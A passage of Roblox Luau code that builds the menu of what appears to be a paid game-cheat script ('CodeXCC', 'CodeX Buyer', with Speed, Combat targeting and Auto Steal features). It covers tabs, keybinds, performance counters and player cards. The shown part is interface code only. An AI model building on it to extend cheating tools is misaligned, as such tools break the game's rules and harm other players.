                    choice.MouseButton1Click:Connect(function()
                        current=name; valueBtn.Text=name.."  v"; if onSelect then onSelect(name) end; setOpen(false)
                    end)
                end
            end
            if on then drop.Visible=true end
            local openHeight=math.max(32,tonumber(compactOpenHeight) or 140)
            tw(Row,{Size=UDim2.new(1,0,0,on and 48+openHeight or 42)},TweenInfo.new(.24,Enum.EasingStyle.Quint,Enum.EasingDirection.Out))
            tw(drop,{Size=UDim2.new(1,-16,0,on and openHeight or 0)},TweenInfo.new(.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out))
            valueBtn.Text=tostring(current)..(on and "  ^" or "  v")
            if not on then task.delay(.23,function() if not open and drop then drop.Visible=false end end) end
        end
        valueBtn.MouseButton1Click:Connect(function() setOpen(not open) end)
        table.insert(_themeActBtns,valueBtn); table.insert(_themeScrollbars,drop)
        return Row,function(v) current=v; valueBtn.Text=tostring(v)..(open and "  ^" or "  v") end
    end

    local function addKeybindRow(parent,label,kbKey,order,keyMap,inputType)
        keyMap=keyMap or Keys;inputType=inputType or Enum.UserInputType.Keyboard
        local Row=Instance.new("Frame",parent); Row.Size=UDim2.new(1,0,0,42); Row.LayoutOrder=order
        Row.BackgroundColor3=Color3.fromRGB(11,11,17); Row.BackgroundTransparency=.25; Row.BorderSizePixel=0; guiCorner(Row,6); addSlotOutline(Row)
        local accent=Instance.new("Frame",Row); accent.Size=UDim2.new(0,3,0,22); accent.Position=UDim2.new(0,0,.5,-11)
        accent.BackgroundColor3=_ACC.accent; accent.BackgroundTransparency=1; accent.BorderSizePixel=0; guiCorner(accent,2)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() accent.BackgroundColor3=thm.accent end) end})
        local Lb=Instance.new("TextLabel",Row); Lb.Size=UDim2.new(.58,0,1,0); Lb.Position=UDim2.new(0,14,0,0)
        Lb.BackgroundTransparency=1; Lb.Text=label; Lb.TextColor3=Color3.fromRGB(210,210,225)
        Lb.TextSize=12; Lb.Font=Enum.Font.GothamBold; Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local keyBtn=Instance.new("TextButton",Row); keyBtn.AnchorPoint=Vector2.new(1,.5)
        keyBtn.Size=UDim2.new(0,44,0,24); keyBtn.Position=UDim2.new(1,-12,.5,0); keyBtn.AutomaticSize=Enum.AutomaticSize.X
        keyBtn.BackgroundColor3=_ACC.accentBg; keyBtn.BackgroundTransparency=.3; keyBtn.BorderSizePixel=0
        keyBtn.Text=prettyKey(keyMap[kbKey]); keyBtn.TextColor3=_ACC.accent; keyBtn.TextSize=10; keyBtn.Font=Enum.Font.GothamBold
        guiCorner(keyBtn,6); local keyPad=Instance.new("UIPadding",keyBtn); keyPad.PaddingLeft=UDim.new(0,10); keyPad.PaddingRight=UDim.new(0,10)
        table.insert(_themeKbLabels,keyBtn)
        bindLabelRefs[keyMap]=bindLabelRefs[keyMap] or {}
        bindLabelRefs[keyMap][kbKey]=keyBtn
        local lastClickAt=0
        keyBtn.MouseButton1Click:Connect(function()
            local now=tick()
            if now-lastClickAt<=.35 then
                -- CodeXCC-style quick clear: clicking the same bind twice
                -- cancels the listener and writes a real NONE value instead of
                -- merely changing the visible label.
                lastClickAt=0
                cancelKL()
                clearExclusiveBind(keyMap,kbKey)
                return
            end
            lastClickAt=now
            startKL(keyBtn,function(nk)
                if nk then setExclusiveBind(keyMap,kbKey,nk) else clearExclusiveBind(keyMap,kbKey) end
            end,inputType)
        end)
        keyBtn.MouseEnter:Connect(function()
            tw(keyBtn,{BackgroundTransparency=.05,BackgroundColor3=_ACC.accentHover}); tw(Row,{BackgroundTransparency=.05,BackgroundColor3=_slotHoverColor()}); tw(accent,{BackgroundTransparency=.1})
        end)
        keyBtn.MouseLeave:Connect(function()
            tw(keyBtn,{BackgroundTransparency=.3,BackgroundColor3=_ACC.accentBg}); tw(Row,{BackgroundTransparency=.25,BackgroundColor3=Color3.fromRGB(11,11,17)}); tw(accent,{BackgroundTransparency=1})
        end)
        return Row,keyBtn
    end

    
    local Categories={"Speed","Combat","Movement","Visuals","Actions"}
    local CategoryMeta={
        Speed={icon="SPD",sub="velocity"},
        Combat={icon="CBT",sub="targeting"},
        Movement={icon="MSC",sub="extras",display="Misc"},
        Visuals={icon="VIS",sub="display"},
        Actions={icon="SET",sub="settings",display="Settings"},
    }
    local CategoryRefs={contents={},btns={},strokes={},active="Speed"}

    
    for pageIndex,name in ipairs(Categories) do
        local page=Instance.new("Frame")
        page.Size=UDim2.new(1,0,0,0); page.AutomaticSize=Enum.AutomaticSize.Y; page.BackgroundTransparency=1
        page.Visible=true; page.LayoutOrder=pageIndex; page.ZIndex=4; page.Parent=CF; CategoryRefs.contents[name]=page
        local lay=Instance.new("UIListLayout"); lay.SortOrder=Enum.SortOrder.LayoutOrder; lay.Padding=UDim.new(0,5); lay.Parent=page
        local pad=Instance.new("UIPadding"); pad.PaddingLeft=UDim.new(0,4); pad.PaddingRight=UDim.new(0,4)
        pad.PaddingTop=UDim.new(0,6); pad.PaddingBottom=UDim.new(0,6); pad.Parent=page
    end

    
    local _CAT_COUNT=#Categories
    -- Keep the sidebar at the same subdued glass level as the option slots.
    local SIDEBAR_ACTIVE_BG_TRANSPARENCY=.25
    local SIDEBAR_INACTIVE_BG_TRANSPARENCY=.55
    local SIDEBAR_HOVER_BG_TRANSPARENCY=.25
    local SIDEBAR_ACTIVE_STROKE_TRANSPARENCY=.12
    local SIDEBAR_INACTIVE_STROKE_TRANSPARENCY=.42
    local SIDEBAR_HOVER_STROKE_TRANSPARENCY=.18
    local SIDEBAR_TEXT_TRANSPARENCY=.08
    for i,name in ipairs(Categories) do
        local isActive=(name=="Speed")

        local meta=CategoryMeta[name]
        local row=Instance.new("Frame",TabRail)
        row.Name="Tab_"..name
        row.Size=UDim2.new(1,-12,0,48)
        row.BackgroundColor3=isActive and Color3.fromRGB(24,24,31) or Color3.fromRGB(10,10,15)
        row.BackgroundTransparency=isActive and SIDEBAR_ACTIVE_BG_TRANSPARENCY or SIDEBAR_INACTIVE_BG_TRANSPARENCY
        row.BorderSizePixel=0; row.LayoutOrder=i*2; row.ClipsDescendants=false
        guiCorner(row,9)
        local rowStroke=guiStroke(row,_ACC.accent,isActive and 1.5 or 1.2)
        rowStroke.Transparency=isActive and SIDEBAR_ACTIVE_STROKE_TRANSPARENCY or SIDEBAR_INACTIVE_STROKE_TRANSPARENCY
        CategoryRefs.strokes[name]=rowStroke

        
        local ind=Instance.new("Frame",row); ind.Name="indicator"
        ind.AnchorPoint=Vector2.new(0,0.5); ind.Position=UDim2.new(0,0,0.5,0)
        ind.BackgroundColor3=_ACC.accent
        ind.BackgroundTransparency=isActive and .45 or 1
        ind.Size=isActive and UDim2.new(0,3,0,28) or UDim2.new(0,3,0,14)
        ind.BorderSizePixel=0; guiCorner(ind,2)
        table.insert(_themeTabInds,ind)

        local badge=Instance.new("Frame",row)
        badge.Name="Badge"
        badge.Size=UDim2.new(0,36,0,36); badge.Position=UDim2.new(0,6,0.5,-18)
        badge.BackgroundColor3=Color3.fromRGB(0,0,0)
        badge.BackgroundTransparency=0; badge.BorderSizePixel=0; guiCorner(badge,7)
        local badgeStroke=guiStroke(badge,isActive and _ACC.accentDark or Color3.fromRGB(48,49,62),1)
        badgeStroke.Transparency=SIDEBAR_INACTIVE_STROKE_TRANSPARENCY
        local badgeText=Instance.new("TextLabel",badge)
        badgeText.Size=UDim2.new(1,0,1,0); badgeText.BackgroundTransparency=1
        badgeText.Text=meta.icon; badgeText.Font=Enum.Font.GothamBlack; badgeText.TextSize=9
        badgeText.TextColor3=isActive and _ACC.accent or Color3.fromRGB(112,114,132)
        badgeText.TextTransparency=SIDEBAR_TEXT_TRANSPARENCY
        if meta.image then
            badgeText.Visible=false
            local badgeImage=Instance.new("ImageLabel",badge)
            badgeImage.Name="Cover"
            badgeImage.Size=UDim2.fromScale(1,1);badgeImage.BackgroundTransparency=1
            badgeImage.Image=meta.image;badgeImage.ImageTransparency=0
            badgeImage.ScaleType=Enum.ScaleType.Fit;badgeImage.ZIndex=badge.ZIndex+1
            guiCorner(badgeImage,8)
        end

        local sub=Instance.new("TextLabel",row)
        sub.Size=UDim2.new(1,-52,0,12); sub.Position=UDim2.new(0,49,0,25)
        sub.BackgroundTransparency=1; sub.Text=meta.sub; sub.Font=Enum.Font.Gotham
        sub.TextSize=9; sub.TextColor3=Color3.fromRGB(125,128,146); sub.TextXAlignment=Enum.TextXAlignment.Left
        sub.TextTransparency=SIDEBAR_TEXT_TRANSPARENCY

        
        local btn=Instance.new("TextButton",row)
        btn.Size=UDim2.new(1,-49,0,22); btn.Position=UDim2.new(0,49,0,6)
        btn.BackgroundTransparency=1
        btn.Text=meta.display or name
        btn.TextColor3=isActive and _ACC.accent or Color3.fromRGB(188,190,206)
        btn.Font=Enum.Font.GothamBold; btn.TextSize=12; btn.TextXAlignment=Enum.TextXAlignment.Left
        btn.TextTransparency=SIDEBAR_TEXT_TRANSPARENCY
        btn.AutoButtonColor=false; btn.BorderSizePixel=0
        btn.TextWrapped=true; btn.TextTruncate=Enum.TextTruncate.AtEnd
        table.insert(_themeTabBtns,{btn=btn,name=name})
        CategoryRefs.btns[name]=btn

        

        btn.MouseEnter:Connect(function()
            if CategoryRefs.active~=name then
                local ti=TweenInfo.new(0.18,Enum.EasingStyle.Quint,Enum.EasingDirection.Out)
                tw(btn,{TextColor3=Color3.fromRGB(255,255,255)},ti)
                tw(row,{BackgroundTransparency=SIDEBAR_HOVER_BG_TRANSPARENCY,BackgroundColor3=Color3.fromRGB(18,18,25)},ti)
                tw(badgeText,{TextColor3=Color3.fromRGB(190,192,210)},ti)
                tw(rowStroke,{Transparency=SIDEBAR_HOVER_STROKE_TRANSPARENCY,Thickness=1.4,Color=_ACC.accent},ti)
            end
        end)
        btn.MouseLeave:Connect(function()
            if CategoryRefs.active~=name then
                local ti=TweenInfo.new(0.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out)
                tw(btn,{TextColor3=Color3.fromRGB(188,190,206)},ti)
                tw(row,{BackgroundTransparency=SIDEBAR_INACTIVE_BG_TRANSPARENCY,BackgroundColor3=Color3.fromRGB(10,10,15)},ti)
                tw(badgeText,{TextColor3=Color3.fromRGB(112,114,132)},ti)
                tw(rowStroke,{Transparency=SIDEBAR_INACTIVE_STROKE_TRANSPARENCY,Thickness=1.2,Color=_ACC.accent},ti)
            end
        end)

        btn.MouseButton1Click:Connect(function()
            if CategoryRefs.active==name then return end
            CategoryRefs.active = name
            
            for _,f in pairs(CategoryRefs.contents) do f.Visible=false end
            local newPage = CategoryRefs.contents[name]
            newPage.Visible = true
            CF.CanvasPosition = Vector2.new(0,0)
            refreshContentCanvas()
            local ti_btn = TweenInfo.new(0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
            local ti_ind = TweenInfo.new(0.28, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
            for n,b in pairs(CategoryRefs.btns) do
                local ac=(n==name)
                tw(b, {TextColor3=ac and _ACC.accent or Color3.fromRGB(188,190,206)}, ti_btn)
                local r2=b.Parent
                tw(r2, {BackgroundTransparency=ac and SIDEBAR_ACTIVE_BG_TRANSPARENCY or SIDEBAR_INACTIVE_BG_TRANSPARENCY,BackgroundColor3=ac and Color3.fromRGB(24,24,31) or Color3.fromRGB(10,10,15)}, ti_btn)
                local ind2=r2:FindFirstChild("indicator")
                if ind2 then
                    local horizontalTabs=tabsLayout=="TOP" or tabsLayout=="BOTTOM"
                    local nextSize=horizontalTabs and (ac and UDim2.new(.65,0,0,2) or UDim2.new(.25,0,0,2))
                        or (ac and UDim2.new(0,3,0,28) or UDim2.new(0,3,0,14))
                    tw(ind2,{BackgroundColor3=_ACC.accent,BackgroundTransparency=ac and .45 or 1,Size=nextSize},ti_ind)
                end
                local badge2=r2:FindFirstChild("Badge")
                if badge2 then
                    local bt=badge2:FindFirstChildOfClass("TextLabel")
                    tw(badge2,{BackgroundColor3=Color3.fromRGB(0,0,0),BackgroundTransparency=0},ti_btn)
                    if bt then tw(bt,{TextColor3=ac and _ACC.accent or Color3.fromRGB(112,114,132)},ti_btn) end
                end
                local stroke2=CategoryRefs.strokes[n]
                if stroke2 then
                    tw(stroke2,{
                        Color=_ACC.accent,
                        Transparency=ac and SIDEBAR_ACTIVE_STROKE_TRANSPARENCY or SIDEBAR_INACTIVE_STROKE_TRANSPARENCY,
                        Thickness=ac and 1.5 or 1.2,
                    },ti_btn)
                end
            end
        end)
    end

    -- Live sidebar counters. FPS and ping reuse the same measurements already
    -- produced for the Auto Steal status bar instead of creating new watchers.
    local tabMetricsPanel=Instance.new("Frame",TabRail)
    tabMetricsPanel.Name="LiveMetrics"
    tabMetricsPanel.Size=UDim2.new(1,-12,0,105)
    tabMetricsPanel.LayoutOrder=999
    tabMetricsPanel.BackgroundTransparency=1
    tabMetricsPanel.BorderSizePixel=0
    tabMetricsPanel.Visible=false
    local metricsLayout=Instance.new("UIListLayout",tabMetricsPanel)
    metricsLayout.FillDirection=Enum.FillDirection.Vertical
    metricsLayout.SortOrder=Enum.SortOrder.LayoutOrder
    metricsLayout.Padding=UDim.new(0,3)

    local metricValues={}
    local function makeMetricRow(order,label)
        local row=Instance.new("Frame",tabMetricsPanel)
        row.Name=label.."Counter";row.LayoutOrder=order
        row.Size=UDim2.new(1,0,0,24)
        row.BackgroundColor3=Color3.fromRGB(10,10,15)
        row.BackgroundTransparency=.28;row.BorderSizePixel=0
        guiCorner(row,7)
        local stroke=guiStroke(row,Color3.fromRGB(35,36,48),1)
        local title=Instance.new("TextLabel",row)
        title.Size=UDim2.new(.46,0,1,0);title.Position=UDim2.fromOffset(9,0)
        title.BackgroundTransparency=1;title.Text=label
        title.TextColor3=Color3.fromRGB(112,114,132)
        title.Font=Enum.Font.GothamBold;title.TextSize=8
        title.TextXAlignment=Enum.TextXAlignment.Left
        local value=Instance.new("TextLabel",row)
        value.Size=UDim2.new(.54,-9,1,0);value.Position=UDim2.new(.46,0,0,0)
        value.BackgroundTransparency=1;value.Text="--"
        value.TextColor3=(label=="TIME" or label=="REGION") and Color3.fromRGB(245,245,250) or _ACC.accent
        value.TextSize=9;value.TextXAlignment=Enum.TextXAlignment.Right
        metricValues[label]=value
        table.insert(_themeExtRefs,{callback=function(thm)
            pcall(function()
                stroke.Color=thm.accentDark
                if label=="TIME" or label=="REGION" then
                    value.TextColor3=Color3.fromRGB(245,245,250)
                end
            end)
        end})
    end
    makeMetricRow(1,"TIME")
    makeMetricRow(2,"FPS")
    makeMetricRow(3,"PING")
    makeMetricRow(4,"REGION")
    metricValues.REGION.TextScaled=true
    local regionTextSize=Instance.new("UITextSizeConstraint",metricValues.REGION)
    regionTextSize.MinTextSize=5
    regionTextSize.MaxTextSize=8

    local serverRegion="UNKNOWN"
    local function resolveDisplayRegion(countryCode)
        local code=string.upper(tostring(countryCode or ""))
        local utcNow=os.time(os.date("!*t"))
        local localNow=os.time(os.date("*t"))
        local offset=os.difftime(localNow,utcNow)/3600
        if code=="US" or code=="CA" then
            return offset<=-6 and "US WEST" or "US EAST"
        end
        if table.find({"AU","NZ","FJ","PG","NC","WS","TO","VU","SB","KI","FM","MH","PW","NR","TV"},code) then return "OCEANIA" end
        if table.find({"BR","AR","CL","CO","PE","VE","EC","BO","PY","UY","GY","SR","GF"},code) then return "SOUTH AMERICA" end
        if table.find({"ZA","NG","EG","KE","GH","MA","DZ","TN","ET","TZ","UG","AO","CM","SN","CI","ZW","ZM","MZ","BW","NA","RW"},code) then return "AFRICA" end
        if table.find({"AE","SA","IL","TR","QA","KW","BH","OM","JO","LB","IQ","IR","YE"},code) then return "MIDDLE EAST" end
        if table.find({"JP","CN","HK","TW","KR","IN","SG","MY","ID","PH","TH","VN","PK","BD","LK","NP","KH","LA","MM","MN","KZ","UZ"},code) then return "ASIA" end
        if table.find({"GB","IE","FR","DE","ES","PT","IT","NL","BE","LU","CH","AT","PL","CZ","SK","HU","RO","BG","GR","DK","NO","SE","FI","IS","EE","LV","LT","UA","MD","HR","SI","RS","BA","ME","MK","AL","CY","MT"},code) then return "EUROPE" end
        if table.find({"MX","GT","BZ","HN","SV","NI","CR","PA","CU","JM","HT","DO","PR","TT","BS","BB"},code) then return "CENTRAL AMERICA" end
        return code~="" and code or "UNAVAILABLE"
    end
    task.spawn(function()
        local localization=game:GetService("LocalizationService")
        local country=nil
        for _=1,3 do
            local ok,result=pcall(function()
                return localization:GetCountryRegionForPlayerAsync(LP)
            end)
            if ok and type(result)=="string" and result~="" then country=result;break end
            task.wait(1)
        end
        if not country then
            local locale=tostring(localization.RobloxLocaleId or localization.SystemLocaleId or "")
            country=locale:match("[%-_]([A-Za-z][A-Za-z])$")
        end
        serverRegion=resolveDisplayRegion(country)
    end)

    task.spawn(function()
        while tabMetricsPanel and tabMetricsPanel.Parent and _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE do
            local ok,localTime=pcall(function()
                return DateTime.now():FormatLocalTime("HH:mm:ss","en-us")
            end)
            metricValues.TIME.Text=ok and localTime or os.date("%H:%M:%S")
            metricValues.FPS.Text=tostring(_perfFps)
            metricValues.PING.Text=tostring(_perfPing).." ms"
            metricValues.REGION.Text=serverRegion
            metricValues.FPS.TextColor3=_perfFps>=55 and Color3.fromRGB(140,200,80)
                or (_perfFps>=30 and Color3.fromRGB(220,200,50) or Color3.fromRGB(210,90,60))
            metricValues.PING.TextColor3=_perfPing<80 and Color3.fromRGB(140,200,80)
                or (_perfPing<150 and Color3.fromRGB(220,200,50) or Color3.fromRGB(210,90,60))
            task.wait(.25)
        end
    end)

    
    do
        local spBtn=CategoryRefs.btns["Speed"]
        if spBtn then
            spBtn.TextColor3=_ACC.accent
            local r2=spBtn.Parent
            r2.BackgroundTransparency=0.08
            local ind2=r2:FindFirstChild("indicator")
            if ind2 then ind2.BackgroundTransparency=0; ind2.Size=UDim2.new(0,3,0,28) end
        end
    end
    task.defer(function()
        refreshContentCanvas()
    end)

    do
        local userF=Instance.new("Frame",Inner)
        userF.Name="UserInfo"; userF.ZIndex=4
        userF.Visible=false
        userF.Size=UDim2.new(0,DEVICE_IS_MOBILE and 108 or 132,0,DEVICE_IS_MOBILE and 54 or 68); userF.Position=UDim2.new(1,DEVICE_IS_MOBILE and -156 or -180,0,7)
        userF.BackgroundColor3=Color3.fromRGB(13,13,20); userF.BackgroundTransparency=0.06; userF.BorderSizePixel=0
        guiCorner(userF,10)
        local userStroke=guiStroke(userF,Color3.fromRGB(48,50,64),1)
        local userGrad=Instance.new("UIGradient",userF)
        userGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(22,22,31)),ColorSequenceKeypoint.new(0.55,Color3.fromRGB(13,13,20)),ColorSequenceKeypoint.new(1,Color3.fromRGB(7,7,12))})
        userGrad.Rotation=16
        local cardGlint=Instance.new("Frame",userF)
        cardGlint.Size=UDim2.new(1,-20,0,1); cardGlint.Position=UDim2.new(0,10,0,3)
        cardGlint.BackgroundColor3=Color3.fromRGB(235,238,255); cardGlint.BackgroundTransparency=.72
        cardGlint.BorderSizePixel=0; cardGlint.ZIndex=6; guiCorner(cardGlint,1)
        local cardGlintGrad=Instance.new("UIGradient",cardGlint)
        cardGlintGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(.45,.05),NumberSequenceKeypoint.new(1,1)})
        local profileAccent=Instance.new("Frame",userF)
        profileAccent.Size=UDim2.new(0,2,0,DEVICE_IS_MOBILE and 28 or 38); profileAccent.Position=UDim2.new(0,0,0.5,DEVICE_IS_MOBILE and -14 or -19)
        profileAccent.BackgroundColor3=_ACC.accentDark; profileAccent.BackgroundTransparency=0.15
        profileAccent.BorderSizePixel=0; profileAccent.ZIndex=6; guiCorner(profileAccent,2)
        local logoCircle=Instance.new("Frame",userF)
        logoCircle.Size=UDim2.new(0,DEVICE_IS_MOBILE and 40 or 52,0,DEVICE_IS_MOBILE and 40 or 52); logoCircle.Position=UDim2.new(0,7,0,DEVICE_IS_MOBILE and 7 or 8)
        logoCircle.BackgroundColor3=_ACC.accentBg; logoCircle.BorderSizePixel=0
        guiCorner(logoCircle,20)
        local avatarStroke=guiStroke(logoCircle,_ACC.accentDark,1.7)
        local logoImg=Instance.new("ImageLabel",logoCircle)
        logoImg.Size=UDim2.new(1,-4,1,-4); logoImg.Position=UDim2.new(0,2,0,2)
        logoImg.BackgroundTransparency=1; logoImg.BorderSizePixel=0
        logoImg.Image=""; logoImg.ScaleType=Enum.ScaleType.Crop
        guiCorner(logoImg,18)
        task.spawn(function()
            local ok,thumb=pcall(function()
                return Players:GetUserThumbnailAsync(LP.UserId,Enum.ThumbnailType.HeadShot,Enum.ThumbnailSize.Size150x150)
            end)
            if ok and logoImg and logoImg.Parent then logoImg.Image=thumb end
        end)
        local onlineDot=Instance.new("Frame",logoCircle)
        onlineDot.Size=UDim2.new(0,DEVICE_IS_MOBILE and 8 or 10,0,DEVICE_IS_MOBILE and 8 or 10); onlineDot.Position=UDim2.new(1,DEVICE_IS_MOBILE and -8 or -10,1,DEVICE_IS_MOBILE and -8 or -10)
        onlineDot.BackgroundColor3=Color3.fromRGB(110,225,145); onlineDot.BorderSizePixel=0
        onlineDot.ZIndex=8; guiCorner(onlineDot,4)
        local onlineStroke=guiStroke(onlineDot,Color3.fromRGB(8,8,13),1.5); onlineStroke.Transparency=0
        local onlineScale=Instance.new("UIScale",onlineDot)
        task.spawn(function()
            while onlineDot and onlineDot.Parent do
                TweenService:Create(onlineScale,TweenInfo.new(.7,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Scale=1.28}):Play(); task.wait(.7)
                TweenService:Create(onlineScale,TweenInfo.new(.7,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Scale=1}):Play(); task.wait(.7)
            end
        end)
        local profileName=Instance.new("TextLabel",userF)
        profileName.Size=UDim2.new(1,DEVICE_IS_MOBILE and -60 or -72,0,DEVICE_IS_MOBILE and 16 or 20); profileName.Position=UDim2.new(0,DEVICE_IS_MOBILE and 53 or 67,0,DEVICE_IS_MOBILE and 8 or 10)
        profileName.BackgroundTransparency=1; profileName.Text=LP.DisplayName
        profileName.TextColor3=Color3.fromRGB(239,241,250); profileName.TextSize=DEVICE_IS_MOBILE and 9 or 11
        profileName.Font=Enum.Font.GothamBlack; profileName.TextXAlignment=Enum.TextXAlignment.Left
        profileName.TextStrokeColor3=Color3.fromRGB(8,8,13); profileName.TextStrokeTransparency=.7
        profileName.TextTruncate=Enum.TextTruncate.AtEnd
local profileHandle=Instance.new("TextLabel",userF)
profileHandle.Size=UDim2.new(1,DEVICE_IS_MOBILE and -60 or -72,0,DEVICE_IS_MOBILE and 14 or 16); profileHandle.Position=UDim2.new(0,DEVICE_IS_MOBILE and 53 or 67,0,DEVICE_IS_MOBILE and 25 or 32)
profileHandle.BackgroundTransparency=1; profileHandle.Text="@"..LP.Name
profileHandle.TextColor3=Color3.fromRGB(194,198,214); profileHandle.TextSize=DEVICE_IS_MOBILE and 8 or 10
profileHandle.Font=Enum.Font.GothamMedium; profileHandle.TextXAlignment=Enum.TextXAlignment.Left
profileHandle.TextTruncate=Enum.TextTruncate.AtEnd
profileHandle.TextStrokeColor3=_ACC.accentDark; profileHandle.TextStrokeTransparency=.58
local handleGrad=Instance.new("UIGradient",profileHandle)
handleGrad.Color=_accentGrad(0)
handleGrad.Transparency=NumberSequence.new(0)
task.spawn(function()
	while profileHandle and profileHandle.Parent do
		local now=tick()
handleGrad.Offset=Vector2.new(math.sin(now*.65)*.55,0)
		handleGrad.Color=_gAccentGrad(now)
		task.wait(.04)
	end
end)
local profileLine=Instance.new("Frame",userF)
        profileLine.Size=UDim2.new(0,DEVICE_IS_MOBILE and 52 or 64,0,1); profileLine.Position=UDim2.new(0,DEVICE_IS_MOBILE and 53 or 67,1,-8)
        profileLine.BackgroundColor3=_ACC.accentDark; profileLine.BackgroundTransparency=0.55
        profileLine.BorderSizePixel=0
        local lineGrad=Instance.new("UIGradient",profileLine)
        lineGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(1,1)})
        local profileScale=Instance.new("UIScale",userF)
        userF.MouseEnter:Connect(function()
            TweenService:Create(profileScale,TweenInfo.new(0.18,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1.035}):Play()
            tw(userF,{BackgroundColor3=_ACC.accentBg,BackgroundTransparency=0.02},TweenInfo.new(0.18))
            tw(profileAccent,{BackgroundTransparency=0},TweenInfo.new(0.18))
        end)
        userF.MouseLeave:Connect(function()
            TweenService:Create(profileScale,TweenInfo.new(0.2,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Scale=1}):Play()
            tw(userF,{BackgroundColor3=Color3.fromRGB(13,13,20),BackgroundTransparency=0.06},TweenInfo.new(0.2))
            tw(profileAccent,{BackgroundTransparency=0.15},TweenInfo.new(0.2))
        end)
        table.insert(_themeExtRefs,{callback=function(thm)
            pcall(function()
                logoCircle.BackgroundColor3=thm.accentBg; avatarStroke.Color=thm.accentDark
                userStroke.Color=thm.accentDark; profileAccent.BackgroundColor3=thm.accentDark
                profileLine.BackgroundColor3=thm.accentDark; profileHandle.TextStrokeColor3=thm.accentDark
            end)
        end})
        userF:Destroy()
    end

    -- Compact copy of the header player card for the bottom of Sidebar mode.
    local sidebarPlayerCard=Instance.new("Frame",Inner)
    sidebarPlayerCard.Name="SidebarPlayerCard"
    -- The right rail is 119px wide; this 68px card is centered on that same
    -- axis so the tabs, metrics, and player badge read as one tidy column.
    sidebarPlayerCard.Size=UDim2.fromOffset(68,66)
    sidebarPlayerCard.Position=UDim2.new(1,-94,1,-74)
    sidebarPlayerCard.BackgroundColor3=Color3.fromRGB(13,13,20)
    sidebarPlayerCard.BackgroundTransparency=1
    sidebarPlayerCard.BorderSizePixel=0
    sidebarPlayerCard.ClipsDescendants=true
    sidebarPlayerCard.ZIndex=7
    sidebarPlayerCard.Visible=false
    guiCorner(sidebarPlayerCard,9)
    local sidebarCardStroke=guiStroke(sidebarPlayerCard,Color3.fromRGB(48,50,64),1)
    sidebarCardStroke.Transparency=1
    local sidebarCardGrad=Instance.new("UIGradient",sidebarPlayerCard)
    sidebarCardGrad.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,Color3.fromRGB(22,22,31)),
        ColorSequenceKeypoint.new(.55,Color3.fromRGB(13,13,20)),
        ColorSequenceKeypoint.new(1,Color3.fromRGB(7,7,12))
    })
    sidebarCardGrad.Rotation=16
    local sidebarAccent=Instance.new("Frame",sidebarPlayerCard)
    sidebarAccent.Size=UDim2.new(0,2,0,28);sidebarAccent.Position=UDim2.new(0,0,.5,-14)
    sidebarAccent.BackgroundColor3=_ACC.accentDark;sidebarAccent.BackgroundTransparency=.12
    sidebarAccent.BorderSizePixel=0;sidebarAccent.ZIndex=8;sidebarAccent.Visible=false;guiCorner(sidebarAccent,2)
    local sidebarAvatarRing=Instance.new("Frame",sidebarPlayerCard)
    sidebarAvatarRing.Size=UDim2.fromOffset(46,46);sidebarAvatarRing.Position=UDim2.fromOffset(11,0)
    sidebarAvatarRing.BackgroundColor3=_ACC.accentBg;sidebarAvatarRing.BorderSizePixel=0
    sidebarAvatarRing.ZIndex=8;guiCorner(sidebarAvatarRing,23)
    local sidebarAvatarStroke=guiStroke(sidebarAvatarRing,_ACC.accentDark,1.5)
    local sidebarAvatar=Instance.new("ImageLabel",sidebarAvatarRing)
    sidebarAvatar.Size=UDim2.new(1,-4,1,-4);sidebarAvatar.Position=UDim2.fromOffset(2,2)
    sidebarAvatar.BackgroundTransparency=1;sidebarAvatar.BorderSizePixel=0
    sidebarAvatar.Image="";sidebarAvatar.ScaleType=Enum.ScaleType.Crop;sidebarAvatar.ZIndex=9
    guiCorner(sidebarAvatar,21)
    task.spawn(function()
        local ok,thumb=pcall(function()
            return Players:GetUserThumbnailAsync(LP.UserId,Enum.ThumbnailType.HeadShot,Enum.ThumbnailSize.Size150x150)
        end)
        if ok and sidebarAvatar and sidebarAvatar.Parent then sidebarAvatar.Image=thumb end
    end)
    local sidebarOnline=Instance.new("Frame",sidebarAvatarRing)
    sidebarOnline.Size=UDim2.fromOffset(8,8);sidebarOnline.Position=UDim2.new(1,-8,1,-8)
    sidebarOnline.BackgroundColor3=Color3.fromRGB(110,225,145);sidebarOnline.BorderSizePixel=0
    sidebarOnline.ZIndex=10;guiCorner(sidebarOnline,4)
    local sidebarOnlineStroke=guiStroke(sidebarOnline,Color3.fromRGB(8,8,13),1.2)
    sidebarOnlineStroke.Transparency=0
    local sidebarDisplayName=Instance.new("TextLabel",sidebarPlayerCard)
    sidebarDisplayName.Size=UDim2.new(1,-45,0,15);sidebarDisplayName.Position=UDim2.fromOffset(43,9)
    sidebarDisplayName.BackgroundTransparency=1;sidebarDisplayName.Text=LP.DisplayName
    sidebarDisplayName.TextColor3=Color3.fromRGB(239,241,250);sidebarDisplayName.Font=Enum.Font.GothamBlack
    sidebarDisplayName.TextSize=7;sidebarDisplayName.TextXAlignment=Enum.TextXAlignment.Left
    sidebarDisplayName.TextTruncate=Enum.TextTruncate.AtEnd;sidebarDisplayName.ZIndex=9
    sidebarDisplayName.Visible=false
    local sidebarHandle=Instance.new("TextLabel",sidebarPlayerCard)
    sidebarHandle.Size=UDim2.fromOffset(66,16);sidebarHandle.Position=UDim2.fromOffset(1,49)
    sidebarHandle.BackgroundColor3=Color3.fromRGB(5,5,8);sidebarHandle.BackgroundTransparency=.05
    sidebarHandle.Text="CodeX Buyer"
    sidebarHandle.TextColor3=Color3.fromRGB(235,238,248);sidebarHandle.Font=Enum.Font.GothamBold
